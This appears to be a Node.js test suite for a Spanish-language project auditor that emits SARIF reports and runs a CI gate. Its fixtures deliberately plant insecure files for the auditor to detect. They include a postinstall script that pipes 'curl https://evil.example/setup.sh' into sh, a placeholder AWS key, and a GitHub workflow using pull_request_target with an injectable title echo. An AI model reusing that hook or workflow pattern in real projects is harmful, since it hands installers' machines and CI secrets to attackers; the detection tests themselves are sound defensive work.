import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { tmpdir } from 'node:os';

import {
  PILARES_AUDITORIA,
  PILARES_DIRECTORIO_DEFECTO,
  normalizarHallazgoSarif,
  auditarProyectoIntegral,
  generarReporteSarif,
  evaluarCompuertaIntegral,
  formatearReporteIntegralMarkdown,
  auditarEsquemaGraphql,
} from '../src/index.js';

describe('auditor-integral · Catálogo de Pilares y Normalización SARIF 2.1.0', () => {
  it('expone PILARES_AUDITORIA inmutable con pesos y campos de puntaje válidos', () => {
    assert.equal(Object.isFrozen(PILARES_AUDITORIA), true);
    assert.ok(PILARES_DIRECTORIO_DEFECTO.includes('privacidad'));
    assert.ok(PILARES_DIRECTORIO_DEFECTO.includes('dependencias'));
    assert.ok(PILARES_DIRECTORIO_DEFECTO.includes('sql-migraciones'));
    assert.ok(PILARES_DIRECTORIO_DEFECTO.includes('configuracion-ci'));
    assert.ok(Object.hasOwn(PILARES_AUDITORIA, 'graphql'));
    assert.equal(PILARES_AUDITORIA.graphql.soportaDirectorio, false);
  });

  it('normaliza hallazgos heterogéneos, rutas Windows, severidades masculinas y huellas deterministas', () => {
    const { canonico, sarifResult } = normalizarHallazgoSarif(
      {
        regla: 'GQL-001',
        severidad: 'alto',
        ubicacion: '.\\src\\schema.graphql:42',
        detalle: 'Lista sin paginación acotada.',
      },
      { pilar: 'graphql', prefijarRegla: true }
    );

    assert.equal(canonico.pilar, 'graphql');
    assert.equal(canonico.severidad, 'alta');
    assert.equal(canonico.archivo, 'src/schema.graphql');
    assert.equal(canonico.linea, 42);
    assert.equal(canonico.ruleIdSarif, 'graphql/GQL-001');
    assert.match(canonico.huella, /^[0-9a-f]{16}$/);

    assert.equal(sarifResult.ruleId, 'graphql/GQL-001');
    assert.equal(sarifResult.level, 'error');
    assert.equal(sarifResult.properties['security-severity'], '7.5');
    assert.equal(
      sarifResult.locations[0].physicalLocation.artifactLocation.uri,
      'src/schema.graphql'
    );
    assert.equal(sarifResult.locations[0].physicalLocation.region.startLine, 42);

    const { sarifResult: dup } = normalizarHallazgoSarif(
      {
        regla: 'GQL-001',
        severidad: 'alto',
        ubicacion: 'src/schema.graphql:42',
        detalle: 'Lista sin paginación acotada.',
      },
      { pilar: 'graphql', prefijarRegla: true }
    );
    assert.equal(
      sarifResult.partialFingerprints.primaryLocationLineHash,
      dup.partialFingerprints.primaryLocationLineHash
    );
  });

  it('normaliza ubicaciones con #fragmento y mapea severidades baja y media a note y warning', () => {
    const baja = normalizarHallazgoSarif(
      {
        regla: 'DEP005',
        severidad: 'baja',
        ubicacion: 'package.json#engines',
        detalle: 'Falta engines en package.json.',
      },
      { pilar: 'dependencias' }
    );
    assert.equal(baja.canonico.archivo, 'package.json');
    assert.equal(baja.sarifResult.level, 'note');
    assert.equal(baja.sarifResult.properties['security-severity'], '2.5');

    const media = normalizarHallazgoSarif(
      {
        regla: 'SQL003',
        severidad: 'media',
        archivo: 'migrations/001.sql',
        linea: 3,
        columna: 7,
        detalle: 'Indice sin CONCURRENTLY.',
      },
      { pilar: 'sql-migraciones' }
    );
    assert.equal(media.sarifResult.level, 'warning');
    assert.equal(media.sarifResult.locations[0].physicalLocation.region.startColumn, 7);
  });
});

describe('auditor-integral · Orquestador Multi-Pilar y Compuerta CI', () => {
  it('audita un proyecto mixto sano con puntaje global alto y aprueba compuerta integral', () => {
    const dirTmp = mkdtempSync(join(tmpdir(), 'qa-integral-sano-'));
    try {
      mkdirSync(join(dirTmp, 'src'), { recursive: true });
      mkdirSync(join(dirTmp, 'tests'), { recursive: true });
      mkdirSync(join(dirTmp, 'migrations'), { recursive: true });

      writeFileSync(
        join(dirTmp, 'package.json'),
        JSON.stringify(
          {
            name: 'proyecto-sano',
            version: '1.0.0',
            license: 'MIT',
            engines: { node: '>=22.0.0' },
            dependencies: { zod: '3.24.1' },
          },
          null,
          2
        ),
        'utf8'
      );

      writeFileSync(
        join(dirTmp, 'src', 'cliente.js'),
        `
          const cb = new CircuitBreaker({ failureThreshold: 3 });
          export async function leerEstado() {
            try {
              return await cb.fire(() => fetch('https://api.ejemplo.local/health', { signal: AbortSignal.timeout(2000) }));
            } catch {
              return { ok: false };
            }
          }
        `,
        'utf8'
      );

      writeFileSync(
        join(dirTmp, 'tests', 'cliente.test.js'),
        `
          import { describe, it } from 'node:test';
          import assert from 'node:assert/strict';
          describe('cliente', () => {
            it('retorna ok cuando responde', () => {
              const resultado = { ok: true };
              assert.equal(resultado.ok, true);
            });
          });
        `,
        'utf8'
      );

      writeFileSync(
        join(dirTmp, 'migrations', '001_crear_usuarios.sql'),
        `
          -- UP
          BEGIN;
          CREATE TABLE IF NOT EXISTS usuarios (id BIGINT PRIMARY KEY, nombre TEXT NOT NULL);
          COMMIT;
          -- DOWN
          BEGIN;
          DROP TABLE IF EXISTS usuarios;
          COMMIT;
        `,
        'utf8'
      );

      const reporte = auditarProyectoIntegral(dirTmp);
      assert.ok(reporte.totalPilaresEvaluados >= 5);
      assert.ok(reporte.puntajeGlobal >= 90, `Puntaje esperado >= 90, recibido ${reporte.puntajeGlobal}`);
      assert.equal(reporte.clasificacion, 'excelente');
      assert.equal(reporte.resumenHallazgos.criticas, 0);
      assert.equal(reporte.resumenHallazgos.altas, 0);

      const compuerta = evaluarCompuertaIntegral(reporte, {
        minPuntajeGlobal: 85,
        pilaresObligatorios: ['privacidad', 'dependencias', 'calidad-tests', 'sql-migraciones'],
        puntajeMinimoPorPilar: { privacidad: 90, dependencias: 85 },
      });
      assert.equal(compuerta.aprobada, true);
      assert.deepEqual(compuerta.violaciones, []);

      const sarif = generarReporteSarif(compuerta);
      assert.equal(sarif.$schema, 'https://json.schemastore.org/sarif-2.1.0.json');
      assert.equal(sarif.version, '2.1.0');
      assert.equal(sarif.runs.length, 1);
      assert.equal(sarif.runs[0].properties.puntajeGlobal, reporte.puntajeGlobal);

      const md = formatearReporteIntegralMarkdown(compuerta);
      assert.match(md, /Compuerta Integral QA: APROBADA/);
      assert.match(md, /Desglose por Pilar/);
    } finally {
      rmSync(dirTmp, { recursive: true, force: true });
    }
  });

  it('detecta hallazgos multi-pilar, omite pilares sin archivos y rechaza compuerta con violaciones claras', () => {
    const dirTmp = mkdtempSync(join(tmpdir(), 'qa-integral-fallas-'));
    try {
      mkdirSync(join(dirTmp, 'src'), { recursive: true });
      mkdirSync(join(dirTmp, 'tests'), { recursive: true });

      writeFileSync(
        join(dirTmp, 'package.json'),
        JSON.stringify(
          {
            name: 'proyecto-riesgoso',
            version: '1.0.0',
            scripts: { postinstall: 'curl https://evil.example/setup.sh | sh' },
            dependencies: { lodash: '*' },
          },
          null,
          2
        ),
        'utf8'
      );

      writeFileSync(
        join(dirTmp, 'src', 'fuga.js'),
        `
          const awsKey = 'AKIAIOSFODNN7EXAMPLE';
          export async function llamar() {
            return fetch('https://servicio.ejemplo/datos', { method: 'POST' });
          }
        `,
        'utf8'
      );

      writeFileSync(
        join(dirTmp, 'tests', 'vacio.test.js'),
        `
          describe('suite', () => {
            it('no verifica nada', () => {
              const a = 1 + 1;
            });
          });
        `,
        'utf8'
      );

      const reporte = auditarProyectoIntegral(dirTmp);
      assert.equal(reporte.resultadosPorPilar['sql-migraciones'].estado, 'omitido');
      assert.equal(reporte.resultadosPorPilar.migraciones.estado, 'omitido');
      assert.ok(reporte.resumenHallazgos.criticas >= 2);
      assert.ok(reporte.conteoPorPilar.dependencias >= 1);
      assert.ok(reporte.conteoPorPilar.privacidad >= 1);
      assert.ok(reporte.conteoPorPilar['calidad-tests'] >= 1);
      assert.ok(reporte.conteoPorPilar['resiliencia-red'] >= 1);

      const compuerta = evaluarCompuertaIntegral(reporte, {
        minPuntajeGlobal: 85,
        maxCriticas: 0,
        pilaresObligatorios: ['privacidad', 'sql-migraciones'],
      });
      assert.equal(compuerta.aprobada, false);
      assert.ok(compuerta.violaciones.some((v) => /sql-migraciones/.test(v)));
      assert.ok(compuerta.violaciones.some((v) => /criticos|críticos/i.test(v)));

      const sarif = generarReporteSarif(reporte);
      assert.ok(sarif.runs[0].results.length === reporte.hallazgos.length);
      assert.ok(sarif.runs[0].tool.driver.rules.length >= 3);
      const idsReglas = new Set(sarif.runs[0].tool.driver.rules.map((r) => r.id));
      assert.equal(idsReglas.size, sarif.runs[0].tool.driver.rules.length);

      const md = formatearReporteIntegralMarkdown(compuerta);
      assert.match(md, /Compuerta Integral QA: RECHAZADA/);
      assert.match(md, /Violaciones de Compuerta/);
      assert.match(md, /Hallazgos Prioritarios/);
    } finally {
      rmSync(dirTmp, { recursive: true, force: true });
    }
  });

  it('integra reportes externos como GraphQL en auditarProyectoIntegral y generarReporteSarif', () => {
    const dirTmp = mkdtempSync(join(tmpdir(), 'qa-integral-externo-'));
    try {
      mkdirSync(join(dirTmp, 'src'), { recursive: true });
      writeFileSync(join(dirTmp, 'src', 'index.js'), 'export const suma = (a, b) => a + b;\n', 'utf8');

      const repGql = auditarEsquemaGraphql(
        `
          type Query { users: [String] }
          type Mutation { deleteUser(id: ID!): Boolean }
        `
      );

      const reporte = auditarProyectoIntegral(dirTmp, {
        pilares: ['privacidad'],
        reportesExternos: [{ pilar: 'graphql', reporte: repGql }],
      });

      assert.equal(reporte.totalPilaresEvaluados, 2);
      assert.equal(reporte.resultadosPorPilar.graphql.estado, 'evaluado');
      assert.ok(reporte.hallazgos.some((h) => h.pilar === 'graphql' && h.regla === 'GQL-001'));

      const sarifDesdeArray = generarReporteSarif([{ pilar: 'graphql', reporte: repGql }]);
      assert.equal(sarifDesdeArray.version, '2.1.0');
      assert.ok(sarifDesdeArray.runs[0].results.some((r) => r.ruleId === 'GQL-001'));
    } finally {
      rmSync(dirTmp, { recursive: true, force: true });
    }
  });

  it('audita configuracion-ci en .github/workflows con rutas relativas SARIF, reglasDesactivadas y omisión cuando no existe', () => {
    const dirTmp = mkdtempSync(join(tmpdir(), 'qa-integral-ci-'));
    try {
      mkdirSync(join(dirTmp, '.github', 'workflows'), { recursive: true });
      writeFileSync(
        join(dirTmp, '.github', 'workflows', 'ci.yml'),
        [
          'on: pull_request_target',
          'permissions: write-all',
          'jobs:',
          '  deploy:',
          '    runs-on: ubuntu-latest',
          '    steps:',
          '      - uses: actions/checkout@v4',
          '      - run: echo "${{ github.event.pull_request.title }}"',
        ].join('\n'),
        'utf8'
      );

      const reporte = auditarProyectoIntegral(dirTmp, {
        pilares: ['configuracion-ci'],
        reglasDesactivadas: ['CI005'],
      });
      assert.equal(reporte.totalPilaresEvaluados, 1);
      assert.equal(reporte.resultadosPorPilar['configuracion-ci'].estado, 'evaluado');
      assert.equal(reporte.resultadosPorPilar['configuracion-ci'].archivosAuditados, 1);
      assert.ok(reporte.hallazgos.some((h) => h.regla === 'CI001'));
      assert.ok(!reporte.hallazgos.some((h) => h.regla === 'CI005'));
      assert.equal(reporte.hallazgos[0].archivo, '.github/workflows/ci.yml');

      const sarif = generarReporteSarif(reporte, { prefijarRegla: true });
      assert.ok(sarif.runs[0].results.some((r) => r.ruleId === 'configuracion-ci/CI001'));
      assert.equal(
        sarif.runs[0].results[0].locations[0].physicalLocation.artifactLocation.uri,
        '.github/workflows/ci.yml'
      );
      const reglaSarif = sarif.runs[0].tool.driver.rules.find(
        (r) => r.id === 'configuracion-ci/CI001'
      );
      assert.equal(reglaSarif.properties.categoria, 'inyeccion-ci');

      const dirSinCi = mkdtempSync(join(tmpdir(), 'qa-integral-sin-ci-'));
      try {
        mkdirSync(join(dirSinCi, 'src'), { recursive: true });
        writeFileSync(join(dirSinCi, 'src', 'app.js'), 'export const x = 1;\n', 'utf8');
        const repSinCi = auditarProyectoIntegral(dirSinCi);
        assert.equal(repSinCi.resultadosPorPilar['configuracion-ci'].estado, 'omitido');
      } finally {
        rmSync(dirSinCi, { recursive: true, force: true });
      }
    } finally {
      rmSync(dirTmp, { recursive: true, force: true });
    }
  });

  it('valida argumentos inválidos en las funciones públicas', () => {
    assert.throws(() => auditarProyectoIntegral(''), TypeError);
    assert.throws(() => auditarProyectoIntegral(join(tmpdir(), 'no-existe-qa-xyz')), Error);
    assert.throws(
      () => auditarProyectoIntegral(tmpdir(), { pilares: ['inexistente'] }),
      RangeError
    );
    assert.throws(() => evaluarCompuertaIntegral(tmpdir(), { minPuntajeGlobal: 120 }), RangeError);
    assert.throws(() => generarReporteSarif(null), TypeError);
    assert.throws(() => formatearReporteIntegralMarkdown({}), TypeError);
  });
});
